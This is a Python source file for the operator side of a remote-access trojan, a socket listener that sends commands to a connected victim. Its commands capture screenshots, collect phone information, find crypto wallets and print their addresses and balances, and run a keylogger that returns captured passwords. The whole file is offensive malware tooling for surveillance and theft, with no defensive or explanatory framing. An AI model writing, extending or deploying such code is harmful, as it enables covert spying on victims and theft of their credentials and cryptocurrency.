import socket
import sys
import json

def listen_for_connections(ip, port):
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.bind((ip, port))
    server.listen(5)

    print(f"[*] Listening for incoming connections on {ip}:{port}")
    client_socket, client_address = server.accept()
    print(f"[*] Accepted connection from {client_address[0]}:{client_address[1]}")

    while True:
        command = input("> ")
        client_socket.send(command.encode())
        if command.lower() == "exit":
            break
        elif command.lower() == "screenshot":
            response = client_socket.recv(1024).decode()
            print(f"< {response}")
            with open("screenshot.png", "wb") as file:
                data = client_socket.recv(1024)
                while data:
                    file.write(data)
                    data = client_socket.recv(1024)
        elif command.lower() == "gather_phone_info":
            response = client_socket.recv(1024).decode()
            print(f"< {response}")
        elif command.lower() == "detect_crypto_wallets":
            response = json.loads(client_socket.recv(1024).decode())
            print(f"< Crypto Wallets Found:")
            for wallet_file, wallet_info in response.items():
                print(f"  {wallet_file}:")
                print(f"    Address: {wallet_info['address']}")
                print(f"    Balance: {wallet_info['balance']}")
        elif command.lower() == "start_keylogging":
            client_socket.send("start_keylogging".encode())
            password = client_socket.recv(1024).decode()
            print(f"< Captured Password: {password}")
        else:
            response = client_socket.recv(1024).decode()
            print(f"< {response}")

if __name__ == "__main__":
    ip = "0.0.0.0"  # Listen on all available network interfaces
    port = 12345
    listen_for_connections(ip, port)
